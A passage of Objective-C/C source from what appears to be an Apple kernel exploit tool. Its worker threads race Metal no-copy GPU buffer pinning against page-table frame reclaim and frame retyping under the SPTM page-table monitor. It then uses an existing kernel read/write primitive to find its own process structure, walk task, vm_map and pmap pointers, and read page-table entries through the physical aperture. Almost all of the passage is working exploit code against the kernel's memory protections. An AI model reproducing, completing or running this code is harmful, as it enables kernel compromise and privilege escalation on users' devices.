        // as XNU_PAGE_TABLE / data frames while UAT unpin is in flight.
        if (gPTBase && gPageSize) {
            uint8_t *slot = gPTBase + ctx->reclaimOffset;
            uint8_t *p = mmap(slot, gPageSize, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p != MAP_FAILED) {
                p[0] = (uint8_t)(i + (unsigned long)ctx->index);
                (void)mprotect(p, gPageSize, PROT_READ);
            }
            (void)mmap(slot, gPageSize, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        }

        fl_bump(3);
        i++;
    }

    for (id<MTLCommandBuffer> cb in inFlight) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [inFlight removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 5: controlled no-copy MTLBuffer pin/unpin -> immediate twig reclaim
//
// Each iteration maps a page from a fixed GPU slot arena, hands that exact
// page to Metal via newBufferWithBytesNoCopy, blits into it, and releases it.
// When the command buffer completes and the buffer is deallocated, the
// deallocator drops the slot mapping (freeing the known frame) and immediately
// faults a page in the worker's dedicated 32 MiB twig so the freshly frozen
// physical frame is targeted for page-table/data-frame reuse right after UAT
// unpin. Ring size 4 < 8 slots per worker guarantees a slot's previous buffer
// deallocator has run before the slot is reused.
// ---------------------------------------------------------------------------

#if SPTM_FL_HAVE_TERMINUS
static bool fl_krw_telemetry_active(void);
static bool fl_krw_fte_read(uint64_t pa, uint8_t *type, uint8_t *flags,
                            uint32_t *lock);
static bool fl_krw_probe_page_pa(uint64_t va, uint64_t *dataPa,
                                 uint64_t *leafPa);
static void fl_krw_record_reclaim_probe(int worker, int slot,
                                        bool haveSlot, uint64_t slotPa,
                                        bool haveTwig, uint64_t twigLeafPa,
                                        uint64_t twigDataPa);
#endif

static void fl_nocopy_reclaim(int worker, int slot)
{
    const unsigned long seq =
        atomic_fetch_add_explicit(&gFL_NoCopyReclaims, 1,
                                  memory_order_relaxed) + 1;
    const bool sample = ((seq & 1023UL) == 0);
    uint64_t slotPa = 0, slotLeafPa = 0;
    bool haveSlotPa = false;
    uint8_t *twigSlot = NULL;
    size_t twigPg = gPageSize;
#if SPTM_FL_HAVE_TERMINUS
    if (sample && gFL_GPUArena && gPageSize && fl_krw_telemetry_active()) {
        uint8_t *slotVaPre = gFL_GPUArena + (size_t)slot * gPageSize;
        haveSlotPa = fl_krw_probe_page_pa((uint64_t)slotVaPre,
                                          &slotPa, &slotLeafPa);
    }
#endif
    const size_t pg = gPageSize;
    if (gFL_GPUArena && pg) {
        uint8_t *slotVa = gFL_GPUArena + (size_t)slot * pg;
        (void)mmap(slotVa, pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
    }
    if (gPTBase && gTwigSpan) {
        while (atomic_exchange_explicit(&gFL_GPUReclaimLock[worker], 1,
                                        memory_order_acquire)) {
            fl_cpu_relax();
        }
        twigSlot = gPTBase + (size_t)(4 + worker) * gTwigSpan;
        twigPg = pg;
        uint8_t *p = mmap(twigSlot, twigPg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            p[0] = 0x5A;
            p[twigPg - 1] = 0xA5;
        }
#if SPTM_FL_HAVE_TERMINUS
        if (sample && p != MAP_FAILED && fl_krw_telemetry_active()) {
            uint64_t twigDataPa = 0, twigLeafPa = 0;
            bool haveTwig = fl_krw_probe_page_pa((uint64_t)twigSlot,
                                                 &twigDataPa, &twigLeafPa);
            fl_krw_record_reclaim_probe(worker, slot,
                                        haveSlotPa, slotPa,
                                        haveTwig, twigLeafPa, twigDataPa);
        }
#else
        (void)sample;
        (void)haveSlotPa;
        (void)slotPa;
        (void)slotLeafPa;
        (void)twigSlot;
        (void)twigPg;
#endif
        (void)mmap(twigSlot, twigPg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        atomic_store_explicit(&gFL_GPUReclaimLock[worker], 0,
                              memory_order_release);
    }
    if (gFL_GPUArena)
        atomic_store_explicit(&gFL_GPUSlotBusy[slot], 0,
                              memory_order_release);
}

struct nocopy_ctx {
    int index;
};

static void *nocopy_gpu_worker(void *arg)
{
    struct nocopy_ctx *ctx = (struct nocopy_ctx *)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFL_GPUArena) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *srcDesc =
        [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                           width:64
                                                          height:64
                                                       mipmapped:NO];
    srcDesc.usage = MTLTextureUsageShaderRead;
    srcDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> srcTex = [device newTextureWithDescriptor:srcDesc];

    NSMutableArray<id<MTLCommandBuffer>> *ring =
        [NSMutableArray arrayWithCapacity:4];
    const int worker = ctx->index;
    const NSUInteger pg = gPageSize;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            if (ring.count >= 4) {
                id<MTLCommandBuffer> old = ring.firstObject;
                if (old.status != MTLCommandBufferStatusCompleted)
                    [old waitUntilCompleted];
                [ring removeObjectAtIndex:0];
                old = nil; // release command buffer -> triggers buffer deallocator
            }

            int slot = worker * 8 + (int)(i & 7u);
            uint32_t spins = 0;
            while (atomic_load_explicit(&gFL_GPUSlotBusy[slot],
                                        memory_order_acquire) &&
                   !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
                fl_cpu_relax();
                if ((++spins & 0xFFFFu) == 0) usleep(50);
            }
            if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

            uint8_t *slotVa = gFL_GPUArena + (size_t)slot * pg;
            uint8_t *p = mmap(slotVa, pg, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) {
                if (atomic_exchange_explicit(&gFL_NoCopyErrLogged, 1,
                                             memory_order_relaxed) == 0) {
                    fl_log("nocopy worker: slot mmap failed errno=%d", errno);
                }
                continue;
            }
            p[0] = 0x33;
            p[pg - 1] = 0xCC;
            atomic_store_explicit(&gFL_GPUSlotBusy[slot], 1,
                                  memory_order_release);

            id<MTLBuffer> buf =
                [device newBufferWithBytesNoCopy:slotVa
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)pointer;
                (void)length;
                fl_nocopy_reclaim(worker, slot);
            }];
            if (!buf) {
                if (atomic_exchange_explicit(&gFL_NoCopyErrLogged, 2,
                                             memory_order_relaxed) == 0) {
                    fl_log("nocopy worker: newBufferWithBytesNoCopy returned nil");
                }
                (void)mmap(slotVa, pg, PROT_NONE,
                           MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
                atomic_store_explicit(&gFL_GPUSlotBusy[slot], 0,
                                      memory_order_release);
                continue;
            }

            id<MTLCommandBuffer> cb = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
            if (blit) {
                [blit copyFromTexture:srcTex
                         sourceSlice:0
                         sourceLevel:0
                        sourceOrigin:MTLOriginMake(0, 0, 0)
                          sourceSize:MTLSizeMake(64, 64, 1)
                            toBuffer:buf
                   destinationOffset:0
              destinationBytesPerRow:256
            destinationBytesPerImage:pg];
                [blit endEncoding];
            }
            [cb commit];
            [ring addObject:cb];
            atomic_fetch_add_explicit(&gFL_NoCopyIters, 1,
                                      memory_order_relaxed);
        }
        i++;
    }

    for (id<MTLCommandBuffer> cb in ring) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [ring removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 6: no-copy MTLBuffer pin/unpin on the SAME signed __TEXT frame
//
// Each iteration maps the signed __TEXT page (same fd/file offset used by the
// RX/RW retype workers), faults it, wraps that mapping in a no-copy MTLBuffer,
// and blits FROM the buffer into a texture. Metal therefore pins the exact
// physical file frame through UAT while the file workers concurrently retype
// that same frame between XNU_USER_EXEC and XNU_DEFAULT. The buffer deallocator
// unmaps our private mapping after the GPU completes.
// ---------------------------------------------------------------------------

struct filegpu_ctx {
    int index;
};

static void *filegpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || gFL_SignedFileFd < 0 || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *dstDesc =
        [MTLTextureDescriptor
            texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                         width:64
                                        height:64
                                     mipmapped:NO];
    dstDesc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    dstDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> dst = [device newTextureWithDescriptor:dstDesc];

    NSMutableArray<id<MTLCommandBuffer>> *ring =
        [NSMutableArray arrayWithCapacity:8];
    const size_t pg = gPageSize;
    const off_t off = gFL_SignedFileOff;
    const int fd = gFL_SignedFileFd;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            if (ring.count >= 8) {
                id<MTLCommandBuffer> old = ring.firstObject;
                if (old.status != MTLCommandBufferStatusCompleted)
                    [old waitUntilCompleted];
                [ring removeObjectAtIndex:0];
                old = nil;
            }

            uint8_t *p = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE, fd, off);
            if (p == MAP_FAILED) {
                if (atomic_exchange_explicit(&gFL_FileGpuErrLogged, 1,
                                             memory_order_relaxed) == 0) {
                    fl_log("filegpu worker: mmap failed errno=%d", errno);
                }
                usleep(1000);
                continue;
            }
            volatile uint8_t v = p[0];
            (void)v;

            id<MTLBuffer> buf =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)munmap(pointer, (size_t)length);
            }];
            if (!buf) {
                if (atomic_exchange_explicit(&gFL_FileGpuErrLogged, 2,
                                             memory_order_relaxed) == 0) {
                    fl_log("filegpu worker: newBufferWithBytesNoCopy(signed page) returned nil");
                }
                munmap(p, pg);
                usleep(1000);
                continue;
            }

            id<MTLCommandBuffer> cb = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
            if (blit) {
                [blit copyFromBuffer:buf
                        sourceOffset:0
                   sourceBytesPerRow:256
                 sourceBytesPerImage:pg
                          sourceSize:MTLSizeMake(64, 64, 1)
                           toTexture:dst
                    destinationSlice:0
                    destinationLevel:0
                   destinationOrigin:MTLOriginMake(0, 0, 0)];
                [blit endEncoding];
            }
            [cb commit];
            [ring addObject:cb];
            atomic_fetch_add_explicit(&gFL_FileGpuIters, 1,
                                      memory_order_relaxed);
        }
    }

    for (id<MTLCommandBuffer> cb in ring) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [ring removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 7: XNU_USER_DEBUG <-> XNU_DEFAULT same-frame race
//
// A shared read/write mapping of a non-code-signed temp file has its vm_map
// entry's vme_xnu_user_debug bit set via KRW. Faulting a page enters frame
// type XNU_USER_DEBUG (0x0f). pwrite()ing the same bytes to the backing file
// dirties the vnode page and triggers pmap_disconnect_options(RETYPE) back
// to XNU_DEFAULT (0x0b), racing the next fault on the exact same frame.
// ---------------------------------------------------------------------------

static void *debug_fault_worker(void *arg)
{
    (void)arg;
    const size_t pg = gPageSize;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (!gFL_DebugMap || !gFL_DebugSize) {
            fl_sleep_ms(1);
            continue;
        }
        for (size_t off = 0; off < gFL_DebugSize; off += pg) {
            volatile uint8_t v = gFL_DebugMap[off];
            (void)v;
        }
        atomic_fetch_add_explicit(&gFL_DebugFaultIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *debug_pwrite_worker(void *arg)
{
    (void)arg;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (gFL_DebugFd < 0 || !gFL_DebugBuf || !gFL_DebugSize) {
            fl_sleep_ms(1);
            continue;
        }
        ssize_t w = pwrite(gFL_DebugFd, gFL_DebugBuf, gFL_DebugSize, 0);
        if (w < 0 && errno == EINTR) continue;
        atomic_fetch_add_explicit(&gFL_DebugPwriteIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *debug_gpu_worker(void *arg)
{
    struct filegpu_ctx *ctx = (struct filegpu_ctx *)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFL_DebugMap || !gFL_DebugSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }
    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *dstDesc =
        [MTLTextureDescriptor
            texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                         width:64
                                        height:64
                                     mipmapped:NO];
    dstDesc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    dstDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> dst = [device newTextureWithDescriptor:dstDesc];
    NSMutableArray<id<MTLCommandBuffer>> *ring =
        [NSMutableArray arrayWithCapacity:8];
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long i = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            if (ring.count >= 8) {
                id<MTLCommandBuffer> old = ring.firstObject;
                if (old.status != MTLCommandBufferStatusCompleted)
                    [old waitUntilCompleted];
                [ring removeObjectAtIndex:0];
                old = nil;
            }
            id<MTLBuffer> buf =
                [device newBufferWithBytesNoCopy:gFL_DebugMap
                                          length:gFL_DebugSize
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)pointer;
                (void)length;
            }];
            if (!buf) {
                if (atomic_exchange_explicit(&gFL_DebugGpuErrLogged, 1,
                                             memory_order_relaxed) == 0) {
                    fl_log("debug gpu worker: newBufferWithBytesNoCopy(debug map) returned nil");
                }
                usleep(1000);
                continue;
            }
            NSUInteger offset = (NSUInteger)((i % npages) * pg);
            id<MTLCommandBuffer> cb = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
            if (blit) {
                [blit copyFromBuffer:buf
                        sourceOffset:offset
                   sourceBytesPerRow:256
                 sourceBytesPerImage:pg
                          sourceSize:MTLSizeMake(64, 64, 1)
                           toTexture:dst
                    destinationSlice:0
                    destinationLevel:0
                   destinationOrigin:MTLOriginMake(0, 0, 0)];
                [blit endEncoding];
            }
            [cb commit];
            [ring addObject:cb];
            atomic_fetch_add_explicit(&gFL_DebugGpuIters, 1,
                                      memory_order_relaxed);
        }
        i++;
    }
    for (id<MTLCommandBuffer> cb in ring) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [ring removeAllObjects];
    (void)ctx;
    return NULL;
}

// ---------------------------------------------------------------------------
// Terminus KRW read-only pmap / PAPT page-table telemetry
// ---------------------------------------------------------------------------

#if SPTM_FL_HAVE_TERMINUS

#define FL_KRW_PAPT_MAX 64u
#define FL_KRW_TWIG_MAX 4u
#define FL_KRW_TABLE_MASK 0x0000ffffffffc000ULL

typedef struct {
    uint64_t pa;
    uint64_t va;
    uint64_t pages;
} fl_papt_range_t;

typedef struct {
    int active;
    int papt_ready;
    int pmap_ready;
    uint32_t va_bits;
    uint64_t slide;
    uint64_t pmap;
    uint64_t map;
    uint64_t root_va;
    uint64_t root_pa;
    fl_papt_range_t papt[FL_KRW_PAPT_MAX];
    unsigned npapt;
    uint64_t last_l3[FL_KRW_TWIG_MAX];
    unsigned l3_changes;
    int fte_ready;
    uint64_t frame_table;
    uint64_t vm_first_phys;
    int last_file_type;
    unsigned long file_type_changes;
    uint8_t last_l3_type[FL_KRW_TWIG_MAX];
    unsigned long l3_type_changes;
} fl_krw_state_t;

static fl_krw_state_t gFLKRW;

static bool fl_krw_rd64(uint64_t addr, uint64_t *out)
{
    if (!addr || !out) return false;
    return krw_kreadbuf(addr, out, sizeof(*out)) == KRWStatusOK;
}

static bool fl_is_aperture_addr(uint64_t a)
{
    return a != 0 && (a >> 40) == 0xfffffdULL;
}

static uint64_t fl_sign_extend_ptr(uint64_t a, unsigned bits)
{
    if (bits == 0 || bits > 48) bits = 42;
    uint64_t mask = (1ULL << bits) - 1ULL;
    uint64_t low = a & mask;
    uint64_t sign = 1ULL << (bits - 1);
    uint64_t canonical = (low & sign) ? (low | ~mask) : low;
    if (bits == 42) {
        uint64_t tag = a & 0x0F00000000000000ULL;
        canonical = (canonical & ~0x0F00000000000000ULL) | tag;
    }
    return canonical;
}

// Mirrors Terminus/LARA pointer canonicalization without depending on LARA's
// kernel_base globals: keep already-canonical (optionally MTE-tagged) pointers,
// otherwise rebuild the canonical address from the low VA bits.
static uint64_t fl_norm_ptr(uint64_t raw)
{
    if (!raw) return 0;
    unsigned bits = gFLKRW.va_bits ? gFLKRW.va_bits : 42;
    uint64_t normalized = raw | 0x0F00000000000000ULL;
    if (fl_sign_extend_ptr(normalized, bits) == normalized) return raw;
    uint64_t decoded = fl_sign_extend_ptr(raw, bits);
    return decoded ? decoded : raw;
}

static bool fl_krw_pa_alias(uint64_t pa, uint64_t *alias)
{
    if (!alias || !pa || (pa & (gPageSize - 1))) return false;
    for (unsigned i = 0; i < gFLKRW.npapt; i++) {
        const fl_papt_range_t *r = &gFLKRW.papt[i];
        uint64_t span = r->pages * 0x4000ULL;
        if (pa < r->pa || pa - r->pa >= span) continue;
        uint64_t a = r->va + (pa - r->pa);
        if (!a || (a >> 48) != 0xffffULL) return false;
        *alias = a;
        return true;
    }
    return false;
}

static bool fl_krw_load_papt(void)
{
    if (gFLKRW.papt_ready) return true;
    if (!krw_is_ready()) return false;
    if (getpagesize() != 0x4000) return false;

    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs.length) return false;
    NSString *path = [docs stringByAppendingPathComponent:
                     @"krw-slide-cache.plist"];
    NSDictionary *cache = [NSDictionary dictionaryWithContentsOfFile:path];
    if (![cache isKindOfClass:NSDictionary.class]) return false;
    NSDictionary *layout = cache[@"kernel_layout"];
    if (![layout isKindOfClass:NSDictionary.class]) return false;

    uint64_t slide = [cache[@"slide"] unsignedLongLongValue];
    uint64_t countField =
        [layout[@"socket_aperture_count"] unsignedLongLongValue];
    uint64_t tableField =
        [layout[@"socket_aperture_table"] unsignedLongLongValue];
    if (!slide || !countField || !tableField) return false;

    KRWInfo info = krw_info();
    gFLKRW.va_bits =
        ((info.kernelBase >> 40) == 0xffffffULL) ? 39u : 42u;
    gFLKRW.slide = slide;

    uint64_t raw = 0;
    if (!fl_krw_rd64(countField + slide, &raw)) return false;
    uint64_t countPtr = fl_norm_ptr(raw);
    uint64_t countWord = 0;
    if (!countPtr || !fl_krw_rd64(countPtr, &countWord) ||
        countWord == 0 || countWord > FL_KRW_PAPT_MAX) {
        return false;
    }

    if (!fl_krw_rd64(tableField + slide, &raw)) return false;
    uint64_t tablePtr = fl_norm_ptr(raw);
    if (!tablePtr) return false;

    unsigned n = (unsigned)countWord;
    for (unsigned i = 0; i < n; i++) {
        uint64_t e[3] = {0, 0, 0};
        if (krw_kreadbuf(tablePtr + (uint64_t)i * 24ULL, e,
                         sizeof(e)) != KRWStatusOK) {
            return false;
        }
        uint64_t pa = e[0], rawVa = e[1], pages = e[2];
        if (!pa || (pa & 0x3fffULL) || pages == 0 ||
            pages > 0x100000ULL) {
            return false;
        }
        uint64_t span = 0;
        uint64_t paEnd = 0;
        if (__builtin_mul_overflow(pages, 0x4000ULL, &span) ||
            __builtin_add_overflow(pa, span, &paEnd)) {
            return false;
        }
        uint64_t va = fl_is_aperture_addr(rawVa) ? rawVa
                                                  : fl_norm_ptr(rawVa);
        if (!va || (va & 0x3fffULL)) return false;
        uint64_t vaEnd = 0;
        if (__builtin_add_overflow(va, span, &vaEnd) ||
            ((vaEnd - 1) >> 48) != 0xffffULL) {
            return false;
        }
        gFLKRW.papt[gFLKRW.npapt++] =
            (fl_papt_range_t){ .pa = pa, .va = va, .pages = pages };
    }
    if (gFLKRW.npapt == 0) return false;
    gFLKRW.papt_ready = 1;
    return true;
}

static uint32_t fl_pidhash32(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

// Resolve our own proc through Terminus's exact-build PID-hash descriptor,
// using only fixed XNU offsets validated on the target (no LARA offsets file).
static uint64_t fl_find_self_proc(void)
{
    uint64_t descAddr = 0;
    int dst = krw_pid_hash_descriptor(&descAddr);
    if (dst != KRWStatusOK || !descAddr) {
        fl_log("krw probe: pidhash descriptor unavailable status=%d addr=0x%llx",
               dst, descAddr);
        return 0;
    }
    uint64_t descriptor = 0;
    if (!fl_krw_rd64(descAddr, &descriptor)) {
        fl_log("krw probe: pidhash descriptor read failed addr=0x%llx", descAddr);
        return 0;
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        fl_log("krw probe: pidhash bad shift descriptor=0x%llx shift=%u",
               descriptor, shift);
        return 0;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        fl_log("krw probe: pidhash bad mask descriptor=0x%llx mask=0x%llx",
               descriptor, mask);
        return 0;
    }
    uint64_t table = fl_norm_ptr(descriptor | 0x00ff000000000000ULL);
    if (!table || (table & 7)) {
        fl_log("krw probe: pidhash bad table descriptor=0x%llx table=0x%llx",
               descriptor, table);
        return 0;
    }

    uint32_t index = fl_pidhash32((uint32_t)getpid()) & (uint32_t)mask;
    uint64_t rawLink = 0;
    if (!fl_krw_rd64(table + (uint64_t)index * 8ULL, &rawLink)) {
        fl_log("krw probe: pidhash bucket read failed table=0x%llx index=%u",
               table, index);
        return 0;
    }
    fl_log("krw probe: pidhash descAddr=0x%llx descriptor=0x%llx "
           "table=0x%llx index=%u bucket=0x%llx",
           descAddr, descriptor, table, index, rawLink);
    for (unsigned chain = 0; chain < 16 && rawLink; chain++) {
        uint64_t link = fl_norm_ptr(rawLink);
        if (!link || (link & 7) || link < 0xa0) {
            fl_log("krw probe: pidhash bad link=0x%llx raw=0x%llx chain=%u",
                   link, rawLink, chain);
            return 0;
        }
        uint64_t proc = link - 0xa0;
        uint32_t pid = 0;
        if (krw_kreadbuf(proc + 0x60, &pid, sizeof(pid)) != KRWStatusOK) {
            fl_log("krw probe: pidhash pid read failed proc=0x%llx", proc);
            return 0;
        }
        fl_log("krw probe: pidhash chain=%u proc=0x%llx pid=%u (want %d)",
               chain, proc, pid, getpid());
        if (pid == (uint32_t)getpid()) return proc;
        if (!fl_krw_rd64(link, &rawLink)) return 0;
    }
    return 0;
}

static bool fl_krw_init_pmap(void)
{
    if (gFLKRW.pmap_ready) return true;
    uint64_t proc = fl_find_self_proc();
    if (!proc) {
        fl_log("krw probe: self proc not found");
        return false;
    }
    uint64_t rawProcRo = 0, rawTask = 0, rawMap = 0, rawPmap = 0;
    if (!fl_krw_rd64(proc + 0x18, &rawProcRo)) {
        fl_log("krw probe: proc_ro read failed proc=0x%llx", proc);
        return false;
    }
    uint64_t procRo = fl_norm_ptr(rawProcRo);
    if (!procRo || !fl_krw_rd64(procRo + 0x8, &rawTask)) {
        fl_log("krw probe: task read failed proc_ro raw=0x%llx norm=0x%llx",
               rawProcRo, procRo);
        return false;
    }
    uint64_t task = fl_norm_ptr(rawTask);
    if (!task || !fl_krw_rd64(task + 0x28, &rawMap)) {
        fl_log("krw probe: vm_map read failed task raw=0x%llx norm=0x%llx",
               rawTask, task);
        return false;
    }
    uint64_t map = fl_norm_ptr(rawMap);
    if (!map || !fl_krw_rd64(map + 0x58, &rawPmap)) {
        fl_log("krw probe: pmap read failed map raw=0x%llx norm=0x%llx",
               rawMap, map);
        return false;
    }
    uint64_t pmap = fl_norm_ptr(rawPmap);
    if (!pmap) {
        fl_log("krw probe: bad pmap raw=0x%llx", rawPmap);
        return false;
    }

    uint64_t rawRootVa = 0, rootPa = 0;
    if (!fl_krw_rd64(pmap + 0, &rawRootVa) ||
        !fl_krw_rd64(pmap + 8, &rootPa)) {
        fl_log("krw probe: root read failed pmap=0x%llx", pmap);
        return false;
    }
    uint64_t rootVa = fl_is_aperture_addr(rawRootVa)
                          ? rawRootVa
                          : fl_norm_ptr(rawRootVa);
    uint64_t mask = gPageSize - 1;
    // Match Terminus's own socket-setup validation: rootVA is the kernel or
    // PAPT mapping of the root table and must agree with rootPA in its low
    // page-offset bits. The low bits are not necessarily zero on this layout.
    if (!rootVa || !rootPa || (rootVa & mask) != (rootPa & mask)) {
        fl_log("krw probe: bad root pmap=0x%llx rawVa=0x%llx va=0x%llx pa=0x%llx",
               pmap, rawRootVa, rootVa, rootPa);
        return false;
    }
    gFLKRW.pmap = pmap;
    gFLKRW.map = map;
    gFLKRW.root_va = rootVa;
    gFLKRW.root_pa = rootPa;
    gFLKRW.pmap_ready = 1;
    fl_log("krw probe: self chain proc=0x%llx proc_ro=0x%llx task=0x%llx "
           "map=0x%llx pmap=0x%llx", proc, procRo, task, map, pmap);
    return true;
}

// Walk root -> mid -> leaf table entry and return the leaf table PA. Does not
// require any valid leaf PTE, so sampling works whether the twig is currently
// mapped or empty.
static bool fl_krw_find_leaf_table(uint64_t va, uint64_t *midPa,
                                   uint64_t *leafPa)
{
    if (!gFLKRW.papt_ready || !gFLKRW.pmap_ready) return false;
    static const unsigned shifts[3] = { 36, 25, 14 };
    uint64_t masks[3] = {
        gFLKRW.va_bits == 42 ? 0x3fULL : 0x7ULL, 0x7ffULL, 0x7ffULL
    };
    uint64_t table = gFLKRW.root_va;
    for (int level = 0; level < 2; level++) {
        uint64_t idx = (va >> shifts[level]) & masks[level];
        uint64_t entry = 0;
        if (!fl_krw_rd64(table + idx * 8ULL, &entry)) return false;
        if ((entry & 3ULL) != 3ULL) return false;
        uint64_t childPa = entry & FL_KRW_TABLE_MASK;
        if (!childPa || (childPa & (gPageSize - 1))) return false;
        uint64_t childVa = 0;
        if (!fl_krw_pa_alias(childPa, &childVa)) return false;
        if (level == 0) {
            if (midPa) *midPa = childPa;
        } else {
            if (leafPa) *leafPa = childPa;
            return true;
        }
        table = childVa;
    }
    return false;
}

static bool fl_krw_probe_address(uint64_t va, uint64_t expect)
{
    uint64_t midPa = 0, leafPa = 0, leafVa = 0;
    if (!fl_krw_find_leaf_table(va, &midPa, &leafPa) ||
        !fl_krw_pa_alias(leafPa, &leafVa)) {
        fl_log("krw probe: leaf table walk failed va=0x%llx", va);
        return false;
    }
    uint64_t idx = (va >> 14) & 0x7ffULL;
    uint64_t pte = 0;
    if (!fl_krw_rd64(leafVa + idx * 8ULL, &pte) ||
        (pte & 3ULL) != 3ULL) {
        fl_log("krw probe: leaf pte invalid va=0x%llx pte=0x%llx",
               va, pte);
        return false;
    }
    uint64_t dataPa = pte & FL_KRW_TABLE_MASK;
    uint64_t dataAlias = 0;
    if (!fl_krw_pa_alias(dataPa, &dataAlias)) {
        fl_log("krw probe: data pa 0x%llx absent from aperture", dataPa);
        return false;
    }
    uint64_t got = 0;
    if (krw_kreadbuf(dataAlias + (va & (gPageSize - 1)), &got,
                     sizeof(got)) != KRWStatusOK) {
        fl_log("krw probe: data alias read failed");
        return false;
    }
    fl_log("krw probe: pmap=0x%llx root=0x%llx/0x%llx mid=0x%llx "
           "l3=0x%llx pte=0x%llx data=0x%llx got=0x%llx expect=0x%llx %s",
           gFLKRW.pmap, gFLKRW.root_va, gFLKRW.root_pa, midPa, leafPa,
           pte, dataPa, got, expect, got == expect ? "OK" : "MISMATCH");
    return got == expect;
}

static bool fl_krw_pte_for_va(uint64_t va, uint64_t *pteOut,
                              uint64_t *leafPaOut)
{
    uint64_t leafPa = 0, leafVa = 0, e = 0;
    if (!fl_krw_find_leaf_table(va, NULL, &leafPa) ||
        !fl_krw_pa_alias(leafPa, &leafVa)) {
        return false;
    }
    uint64_t idx = (va >> 14) & 0x7ffULL;
    if (!fl_krw_rd64(leafVa + idx * 8ULL, &e)) return false;
    if ((e & 3ULL) != 3ULL) return false;
    if (pteOut) *pteOut = e;
    if (leafPaOut) *leafPaOut = leafPa;
    return true;
}

static bool fl_krw_telemetry_active(void)
{
    return gFLKRW.active != 0;
}

static bool fl_krw_probe_page_pa(uint64_t va, uint64_t *dataPa,
                                 uint64_t *leafPa)
{
    if (!gFLKRW.active || !gPageSize) return false;
    uint64_t pte = 0, l3 = 0;
    if (!fl_krw_pte_for_va(va, &pte, &l3)) return false;
    if (dataPa)
        *dataPa = (pte & FL_KRW_TABLE_MASK) | (va & (gPageSize - 1));
    if (leafPa) *leafPa = l3;
    return true;
}

static void fl_krw_record_reclaim_probe(int worker, int slot,
                                        bool haveSlot, uint64_t slotPa,
                                        bool haveTwig, uint64_t twigLeafPa,
                                        uint64_t twigDataPa)
{
